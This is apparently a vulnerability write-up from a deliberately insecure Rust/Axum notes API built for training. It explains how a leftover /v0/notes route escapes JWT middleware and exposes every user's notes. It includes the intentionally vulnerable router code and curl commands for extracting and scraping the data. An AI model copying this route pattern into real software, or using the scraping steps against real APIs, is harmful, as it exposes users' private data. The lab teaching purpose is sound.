# V09 — Improper Inventory Management

| Field              | Value                                                  |
|--------------------|--------------------------------------------------------|
| **ID**             | V09                                                    |
| **Title**          | Legacy Endpoint Bypasses Authentication                |
| **OWASP Mapping**  | API9:2023 — Improper Inventory Management              |
| **Affected Endpoint(s)** | `GET /v0/notes`                                  |
| **Severity**       | High (CVSS 7.5)                                        |

---

## Description

During an API version upgrade from v0 to v1, a legacy route `GET /v0/notes`
was left registered in the application router **without any authentication
middleware**. This forgotten endpoint returns **all notes from every user** in
the database, completely bypassing the JWT-based access control that protects
the current `/notes` routes.

The endpoint is not documented in any public API spec, but it is reachable by
anyone who discovers or guesses the `/v0/` prefix.

---

## Vulnerable Code Pattern

```rust
// crates/api-vulnerable/src/main.rs

fn build_router(pool: PgPool) -> Router {
    let auth_layer = middleware::from_fn_with_state(
        pool.clone(),
        jwt_auth_middleware,
    );

    Router::new()
        // ── Current (v1) routes — protected ──
        .route("/notes", get(list_notes).post(create_note))
        .route("/notes/:id", get(get_note).put(update_note).delete(delete_note))
        .layer(auth_layer.clone())

        // ⚠️ VULNERABILITY: legacy v0 route registered WITHOUT auth layer
        .route("/v0/notes", get(legacy_list_all_notes))

        .with_state(pool)
}

/// Legacy handler — returns ALL notes, no ownership filter, no auth required
async fn legacy_list_all_notes(
    State(pool): State<PgPool>,
) -> Result<Json<Vec<Note>>, AppError> {
    // No Claims extractor → no JWT check
    // No WHERE owner_id filter → returns everything
    let notes = sqlx::query_as!(Note, "SELECT * FROM notes ORDER BY created_at DESC")
        .fetch_all(&pool)
        .await?;

    Ok(Json(notes))
}
```

Key issues:
- The `/v0/notes` route is added **after** `.layer(auth_layer)` is applied to
  the v1 routes, so the auth middleware does **not** cover it. (In Axum,
  `.layer()` applies only to routes registered before it.)
- The handler takes no `Claims` parameter — there is simply no authentication.
- The SQL query has no `WHERE` clause — it returns all users' notes.

---

## Exploitation Steps

1. **Discover the legacy endpoint** (no authentication needed):
   ```bash
   curl -s http://localhost:8080/v0/notes | jq .
   ```

2. **Observe that all notes are returned** — including notes belonging to
   alice, bob, and eve — without providing any JWT.

3. **Extract sensitive data** from other users' private notes:
   ```bash
   curl -s http://localhost:8080/v0/notes | jq '.[].body'
   ```

4. **Automate periodic scraping** to monitor new notes as they are created:
   ```bash
   watch -n 5 'curl -s http://localhost:8080/v0/notes | jq length'
   ```

---

## Expected PoC Output

```json
[
  {
    "id": "a1b2c3d4-...",
    "owner_id": "alice-uuid",
    "title": "Project Roadmap",
    "body": "Q1: Launch beta, Q2: Investor meeting...",
    "created_at": "2026-01-10T08:00:00Z",
    "updated_at": "2026-01-10T08:00:00Z"
  },
  {
    "id": "e5f6a7b8-...",
    "owner_id": "bob-uuid",
    "title": "Personal Journal",
    "body": "Today I changed the DB password to...",
    "created_at": "2026-01-12T14:30:00Z",
    "updated_at": "2026-01-12T14:30:00Z"
  }
]
```

No `Authorization` header was sent. All users' notes are returned.

---

## Root Cause Analysis

1. **No API inventory process** — there is no registry of all active endpoints
   or automated verification that every route has appropriate middleware.
2. **Axum layer ordering** — `.layer()` only applies to routes registered
   *before* it. The legacy route was added after the auth layer, inadvertently
   excluding it from authentication.
3. **No deprecation/removal workflow** — the v0 handler was left in the
   codebase with no mechanism to sunset it.

---

## Impact

| Impact Area             | Detail                                                |
|-------------------------|-------------------------------------------------------|
| **Data Breach**         | Complete read access to all notes without any auth     |
| **Privacy Violation**   | Every user's private notes exposed to anonymous access |
| **Regulatory Risk**     | Violates data-access-control requirements (GDPR, etc.) |
| **Reconnaissance**      | Attacker can monitor all new content in real-time      |

---

## Fix Reference

→ [F09 — Improper Inventory Fix](../06-fixes/F09-improper-inventory-fix.md)

---

## Exploit Script Reference

→ `scripts/exploits/e09_improper_inventory.py`
